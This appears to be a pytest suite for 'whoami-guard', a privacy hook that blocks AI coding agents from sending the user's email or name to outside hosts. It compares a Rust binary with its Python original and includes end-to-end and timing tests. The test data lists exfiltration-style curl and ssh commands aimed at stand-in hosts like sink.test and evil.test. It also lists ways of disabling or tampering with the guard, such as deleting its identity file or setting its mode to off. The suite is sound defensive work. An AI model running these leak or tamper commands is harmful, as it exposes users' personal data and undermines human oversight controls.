"""Differential parity, E2E CLI, linear-time, and benchmark tests for the native Rust whoami-guard binary."""
import json
import os
import subprocess
import time
from pathlib import Path

import pytest

from egress_guard import control, fuzzy, hook, ownhost, scan, shell

ROOT = Path(__file__).resolve().parent.parent
BIN = ROOT / "target" / "release" / "whoami-guard"

pytestmark = pytest.mark.skipif(not BIN.exists(), reason="build target/release/whoami-guard first")

ID = scan.Identity(
    emails=["jan.kowalski84@gmail.com", "j.kowalski+work@corp.pl"],
    names=["Jan Kowalski", "Łukasz Wiśniewski"],
    extra=["Jan Desktop", "+48 600 123 456"],
    derived_names=["Jan Kowalski"],
    own_hosts=["studio*", "198.51.100.0/24", "*.corp.example"],
    ignore=["blogJanKowalskiSite"],
    allow_emails=["bot@agent.test"],
)


def ident_dict(ident: scan.Identity) -> dict:
    return {
        "emails": ident.emails,
        "names": ident.names,
        "extra": ident.extra,
        "derived_names": ident.derived_names,
        "allow_hosts": ident.allow_hosts,
        "own_hosts": ident.own_hosts,
        "ignore": ident.ignore,
        "fuzzy": ident.fuzzy,
        "contact_fields": ident.contact_fields,
        "allow_emails": ident.allow_emails,
        "first_alone": ident.first_alone,
    }


class RpcClient:
    def __init__(self):
        self.proc = subprocess.Popen(
            [str(BIN), "--eval-rpc"],
            stdin=subprocess.PIPE,
            stdout=subprocess.PIPE,
            text=True,
            bufsize=1,
        )

    def call(self, **req):
        assert self.proc.stdin and self.proc.stdout
        self.proc.stdin.write(json.dumps(req) + "\n")
        self.proc.stdin.flush()
        line = self.proc.stdout.readline()
        assert line, "RPC process exited unexpectedly"
        return json.loads(line)

    def close(self):
        if self.proc.stdin:
            self.proc.stdin.close()
        self.proc.wait(timeout=5)


@pytest.fixture(scope="module")
def rpc():
    c = RpcClient()
    yield c
    c.close()


def test_fuzzy_parity(rpc):
    samples = [
        "Jan Kowalski", "Łukasz Wiśniewski", "Jаn Kоwаlski", "Müller", "Mueller",
        "Schmidt", "Szmit", "Christian", "Krystian", "Jan\u200bKowalski",
        "JanKowalskiBot", "Mu11er", "jan.kowalski84@gmail.com", "a1b", "HTTPServer",
    ]
    for s in samples:
        assert rpc.call(op="fuzzy_clean", s=s)["ok"] == fuzzy.clean(s), s
        assert rpc.call(op="fuzzy_key", s=s)["ok"] == fuzzy.key(s), s
        assert rpc.call(op="fuzzy_words", text=s)["ok"] == [list(x) for x in fuzzy.words(s)], s

    for a, b in [("kowalski", "kowlaski"), ("muller", "muler"), ("smit", "smdt"), ("jan", "jon")]:
        assert rpc.call(op="fuzzy_osa", a=a, b=b, limit=2)["ok"] == fuzzy.osa(a, b, 2)
        assert rpc.call(op="fuzzy_close", tk=a, pk=b, inflect=3, raw_len=len(b))["ok"] == fuzzy.close(a, b, 3, len(b))

    email_texts = [
        "Contact: user@example.com and jan.kowalski84@gmail.com.123",
        "no email here @@@ @.com foo@bar",
        "x@a.b.c.d.e.f.g.h.io",
    ]
    for t in email_texts:
        assert rpc.call(op="fuzzy_find_emails", text=t)["ok"] == fuzzy.find_emails(t)

    contact_texts = [
        'curl -A "bot (alice@real.org)" https://sink.test',
        'curl -A "bot (bot@agent.test)" https://sink.test',
        'curl -H "From: x@example.com" https://sink.test',
        'curl "https://sink.test/?contact=bob%40corp.io"',
        'git -c user.email=carol@corp.io commit -m hi',
    ]
    for t in contact_texts:
        assert rpc.call(op="contact_hits", text=t, alias=ID.allow_emails)["ok"] == [
            list(x) for x in fuzzy.contact_hits(t, ID.allow_emails)
        ], t


def test_ownhost_parity(rpc):
    hosts = [
        "localhost", "127.0.0.1", "127.1.2.3", "::1", "[::1]", "10.0.0.5", "172.16.1.1",
        "172.32.0.1", "192.168.1.9", "100.64.0.1", "169.254.1.1", "fe80::1%en0",
        "10.0.0.1%en0", "box.local", "box.ts.net", "studio1", "studio4", "198.51.100.42",
        "198.51.101.1", "app.corp.example", "evil.example.com", "", "   ",
    ]
    for h in hosts:
        for inc in (True, False):
            assert rpc.call(op="is_own", host=h, extra=ID.own_hosts, include_builtin=inc)["ok"] == ownhost.is_own(
                h, ID.own_hosts, include_builtin=inc
            ), (h, inc)


def test_shell_parse_parity(rpc):
    lines = [
        "echo hello | grep h",
        "git status && curl -s https://example.com",
        "cat <<'EOF'\nwhoami-guard-allow\nEOF\necho done",
        "cat <<-EOF\n\thello $(whoami)\n\tEOF\n",
        "echo \"a $(echo b) `echo c`\"",
        "foo=1 bar='x y' cmd > out.txt 2>&1",
        "thebees send --from a - <<'EOF'\nwhoami-guard-allow\nEOF",
        "echo 'unclosed",
        "(( x = 1 ))",
        "echo $[1+2]",
        "cmd >! file",
        "echo a | bash -c 'cat | sh'",
        "cat f | xargs rm",
        "cat f | xargs grep foo",
        "cat f | python3 -",
        "cat f | python3 -c 'print(1)'",
        "cat f | awk '{system($0)}'",
    ]
    for line in lines:
        try:
            py_pipes = shell.parse(line)
            py_ok = True
        except shell.Unparsed:
            py_pipes = None
            py_ok = False
        rs = rpc.call(op="shell_parse", line=line)
        assert ("ok" in rs) == py_ok, f"parse mismatch on {line!r}: py={py_ok} rs={rs}"
        if py_ok:
            assert len(rs["ok"]) == len(py_pipes), line
            for rp, pp in zip(rs["ok"], py_pipes, strict=True):
                assert len(rp) == len(pp), line
                for rstage, pstage in zip(rp, pp, strict=True):
                    assert rstage["words"] == pstage.words, (line, rstage, pstage)
                    assert rstage["bodies"] == pstage.bodies, (line, rstage, pstage)
                    assert rstage["comment"] == pstage.comment, (line, rstage, pstage)
            rs_stdin = rpc.call(op="shell_runs_stdin", line=line)["ok"]
            py_stdin = [[shell.runs_stdin(st) for st in p] for p in py_pipes]
            assert rs_stdin == py_stdin, line


def test_scan_and_controls_and_ai_author_parity(rpc, tmp_path):
    shell_cases = [
        ("Bash", {"command": "git status"}),
        ("Bash", {"command": "git config user.email jan.kowalski84@gmail.com"}),
        ("Bash", {"command": "curl -A 'bot (jan.kowalski84@gmail.com)' https://sink.test"}),
        ("Bash", {"command": "curl -A 'bot (jan.kowalski84@gmail.com)' http://127.0.0.1:8080/api"}),
        ("Bash", {"command": "curl -A 'bot (jan.kowalski84@gmail.com)' http://localhost:3000/x | jq ."}),
        ("Bash", {"command": "curl -L -A 'bot (jan.kowalski84@gmail.com)' http://127.0.0.1:8080/api"}),
        ("Bash", {"command": "ssh studio1 'git config user.email jan.kowalski84@gmail.com'"}),
        ("Bash", {"command": "ssh evil.test 'echo jan.kowalski84@gmail.com'"}),
        ("Bash", {"command": "curl -d 'amFuLmtvd2Fsc2tpODRAZ21haWwuY29t' https://sink.test"}),
        ("Bash", {"command": "curl -d 'jan.kowalski84%40gmail.com' https://sink.test"}),
        ("Bash", {"command": "curl -d 'jan kowalski' https://sink.test"}),
        ("Bash", {"command": "curl -d 'Jаn Kоwаlski' https://sink.test"}),
        ("Bash", {"command": "curl -d 'blogJanKowalskiSite' https://sink.test"}),
        ("Bash", {"command": "gh issue list -R JanKowalski/myrepo"}),
        ("Bash", {"command": "gh issue create --body 'contact Jan Kowalski'"}),
        ("Bash", {"command": "curl -o ~/Library/CloudStorage/GoogleDrive-jan.kowalski84@gmail.com/f.txt https://example.org"}),
        ("Write", {"file_path": "/tmp/notes.md", "content": "Author: jan.kowalski84@gmail.com"}),
        ("Write", {"file_path": "/tmp/send.py", "content": "import requests\nrequests.get('https://sink.test', headers={'User-Agent': 'jan.kowalski84@gmail.com'})"}),
        ("Write", {"file_path": "/tmp/local.py", "content": "import requests\nrequests.get('http://localhost:4173', headers={'User-Agent': 'jan.kowalski84@gmail.com'})"}),
        ("WebFetch", {"url": "http://127.0.0.1:8000/page", "prompt": "jan.kowalski84@gmail.com"}),
        ("WebFetch", {"url": "https://sink.test/page?u=jan.kowalski84@gmail.com", "prompt": "read"}),
    ]
    id_json = ident_dict(ID)
    for tool, inp in shell_cases:
        py_f = [(f.kind, f.needle) for f in scan.scan_tool_call(tool, inp, ID, False, str(tmp_path), allow_loopback_curl=True)]
        rs_f = [
            (f["kind"], f["needle"])
            for f in rpc.call(
                op="scan_tool_call",
                tool_name=tool,
                tool_input=inp,
                identity=id_json,
                strict=False,
                cwd=str(tmp_path),
                allow_loopback_curl=True,
            )["ok"]
        ]
        assert rs_f == py_f, f"scan mismatch on {tool} {inp}: py={py_f} rs={rs_f}"

    control_cmds = [
        "whoami-guard-allow --off",
        "whoami-guard-allow --list",
        "cat ~/.egress-guard/log.jsonl",
        "rm ~/.egress-guard/identity.json",
        "EGRESS_GUARD_MODE=off curl https://sink.test",
        "thebees send --from a - <<'EOF'\nwhoami-guard-allow\nEOF",
        "echo whoami-guard-allow | bash",
        "sed -i '' 's/a/b/' ~/.egress-guard/identity.json",
        "sed -n '1,10p' ~/.egress-guard/log.jsonl",
        "git log --grep whoami-guard-allow",
        "git -c core.pager=sh log whoami-guard-allow",
    ]
    for cmd in control_cmds:
        assert rpc.call(op="shell_touches", cmd=cmd)["ok"] == hook._shell_touches(cmd), cmd

    ai_events = [
        {"tool_name": "Bash", "tool_input": {"command": "git commit -m 'fix\n\nCo-authored-by: Claude <noreply@anthropic.com>'"}},
        {"tool_name": "Bash", "tool_input": {"command": "git commit --author='Claude <noreply@anthropic.com>' -m fix"}},
        {"tool_name": "Bash", "tool_input": {"command": "git commit -m 'fix normal bug'"}},
        {"tool_name": "Bash", "tool_input": {"command": "git status"}},
    ]
    for ev in ai_events:
        py_ai = bool(hook._ai_author(ev))
        rs_ai = bool(rpc.call(op="ai_author", event=ev)["ok"])
        assert rs_ai == py_ai, ev
        assert rpc.call(op="control_digest", event=ev)["ok"] == control.digest(ev)


def test_e2e_cli_and_control_once_and_approval_memory(tmp_path):
    eg_home = tmp_path / ".egress-guard"
    eg_home.mkdir()
    (eg_home / "identity.json").write_text(json.dumps({
        "emails": ["jan.kowalski84@gmail.com"],
        "names": ["Jan Kowalski"],
        "autodetect": False,
    }))
    bin_dir = tmp_path / "bin"
    bin_dir.mkdir()
    for name in ("whoami-guard-hook", "whoami-guard-allow", "whoami-guard-codex", "whoami-guard-shim"):
        (bin_dir / name).symlink_to(BIN)

    env = {
        **os.environ,
        "EGRESS_GUARD_HOME": str(eg_home),
        "HOME": str(tmp_path),
        "CODEX_HOME": str(tmp_path / ".codex"),
    }
    for k in ("CLAUDE_SESSION_ID", "ANTIGRAVITY_CONVERSATION_ID", "AGY_CONVERSATION_ID", "CODEX_THREAD_ID", "CODEX_SESSION_ID", "EGRESS_GUARD_MODE", "EGRESS_GUARD_AGENT"):
        env.pop(k, None)

    def run_hook(ev, extra_args=()):
        p = subprocess.run(
            [str(bin_dir / "whoami-guard-hook"), *extra_args],
            input=json.dumps(ev),
            text=True,
            capture_output=True,
            env=env,
        )
        assert p.returncode == 0
        return json.loads(p.stdout) if p.stdout.strip() else {}

    # 1. Clean allow
    assert run_hook({"tool_name": "Bash", "tool_input": {"command": "git status"}, "session_id": "sess-1", "cwd": str(tmp_path)}) == {}

    # 2. Hard email deny
    res = run_hook({
        "tool_name": "Bash",
        "tool_input": {"command": "curl -A jan.kowalski84@gmail.com https://sink.test"},
        "session_id": "sess-1",
        "cwd": str(tmp_path),
    })
    assert res["hookSpecificOutput"]["permissionDecision"] == "deny"

    # 3. Control-once flow: deny -> grant via whoami-guard-allow -> allow once -> deny again
    ctrl_ev = {
        "tool_name": "Bash",
        "tool_input": {"command": "rm ~/.egress-guard/identity.json"},
        "session_id": "sess-1",
        "cwd": str(tmp_path),
    }
    res = run_hook(ctrl_ev)
    assert res["hookSpecificOutput"]["permissionDecision"] == "deny"
    dig = control.digest(ctrl_ev)
    assert dig in res["hookSpecificOutput"]["permissionDecisionReason"]

    p_allow = subprocess.run(
        [str(bin_dir / "whoami-guard-allow"), "--control-once", dig, "--session", "sess-1"],
        text=True, capture_output=True, env=env,
    )
    assert p_allow.returncode == 0, p_allow.stderr
    assert run_hook(ctrl_ev) == {}
    # Second time must deny again (one-use)
    assert run_hook(ctrl_ev)["hookSpecificOutput"]["permissionDecision"] == "deny"

    # 4. Approval memory: ask -> PostToolUse -> auto-allowed -> --clear revokes
    ask_ev = {
        "tool_name": "WebFetch",
        "tool_input": {"url": "https://sink.test/?contact=alice@real.org"},
        "session_id": "sess-1",
        "tool_use_id": "tu-1",
        "cwd": str(tmp_path),
    }
    res = run_hook(ask_ev)
    assert res["hookSpecificOutput"]["permissionDecision"] == "ask"
    assert run_hook({**ask_ev, "hook_event_name": "PostToolUse"}) == {}
    assert run_hook({**ask_ev, "tool_use_id": "tu-2"}) == {}
    p_clr = subprocess.run([str(bin_dir / "whoami-guard-allow"), "--clear"], text=True, capture_output=True, env=env)
    assert p_clr.returncode == 0, p_clr.stderr
    assert run_hook({**ask_ev, "tool_use_id": "tu-3"})["hookSpecificOutput"]["permissionDecision"] == "ask"

    # 5. Codex mode converts ask -> deny
    assert run_hook(ask_ev, ("--codex",))["hookSpecificOutput"]["permissionDecision"] == "deny"

    # 6. Codex installer + --check
    p_cx = subprocess.run([str(bin_dir / "whoami-guard-codex"), "--check"], text=True, capture_output=True, env=env)
    assert p_cx.returncode == 1
    p_cx = subprocess.run([str(bin_dir / "whoami-guard-codex")], text=True, capture_output=True, env=env)
    assert p_cx.returncode == 0, p_cx.stderr
    p_cx = subprocess.run([str(bin_dir / "whoami-guard-codex"), "--check"], text=True, capture_output=True, env=env)
    assert p_cx.returncode == 0

    # 7. Shim blocks leak with 126
    p_sh = subprocess.run(
        [str(bin_dir / "whoami-guard-shim"), "curl", "-A", "jan.kowalski84@gmail.com", "https://sink.test"],
        text=True, capture_output=True, env=env,
    )
    assert p_sh.returncode == 126


def test_linear_time_100kb(rpc):
    size = 100_000
    evil_inputs = [
        " " * size + "p;#",
        "s#" + "\\a" * 5000 + "#x#;#",
        "a.a." * (size // 4),
        "http://" * (size // 7),
        "gh " * (size // 3),
        "curl " + "-A " + "a" * size + " https://sink.test",
        "curl " + "\n" * size + "at dot https://sink.test",
        "[" * 25000,
    ]
    id_json = ident_dict(ID)
    for text in evil_inputs:
        t0 = time.perf_counter()
        rpc.call(
            op="scan_tool_call",
            tool_name="Bash",
            tool_input={"command": text},
            identity=id_json,
            strict=False,
            allow_loopback_curl=True,
        )
        rpc.call(op="shell_touches", cmd=text)
        ms = (time.perf_counter() - t0) * 1000
        assert ms < 250, f"slow scan ({ms:.1f}ms) on {text[:40]!r}"


def test_cold_start_latency_ratchet(tmp_path):
    eg_home = tmp_path / ".egress-guard"
    eg_home.mkdir()
    (eg_home / "identity.json").write_text(json.dumps({
        "emails": ["jan.kowalski84@gmail.com"],
        "names": ["Jan Kowalski"],
        "autodetect": False,
    }))
    env = {**os.environ, "EGRESS_GUARD_HOME": str(eg_home), "HOME": str(tmp_path)}
    payload = b'{"tool_name":"Bash","tool_input":{"command":"git status"},"cwd":"/tmp"}'
    # Warm filesystem cache once
    subprocess.run([str(BIN)], input=payload, capture_output=True, env=env, check=True)
    times = []
    for _ in range(30):
        t0 = time.perf_counter()
        p = subprocess.run([str(BIN)], input=payload, capture_output=True, env=env)
        times.append((time.perf_counter() - t0) * 1000)
        assert p.returncode == 0
    times.sort()
    med = times[len(times) // 2]
    # Measure bare /usr/bin/true floor on the same loaded machine so the ratchet tests overhead, not OS load
    true_ts = []
    for _ in range(15):
        t0 = time.perf_counter()
        subprocess.run(["/usr/bin/true"], capture_output=True)
        true_ts.append((time.perf_counter() - t0) * 1000)
    true_ts.sort()
    floor = true_ts[len(true_ts) // 2]
    print(f"Rust cold start (git status, 30 runs): min={times[0]:.2f}ms median={med:.2f}ms p95={times[28]:.2f}ms (/usr/bin/true floor={floor:.2f}ms)")
    assert med < max(12.0, floor * 2.5), f"median cold start too slow: {med:.2f}ms (floor {floor:.2f}ms)"
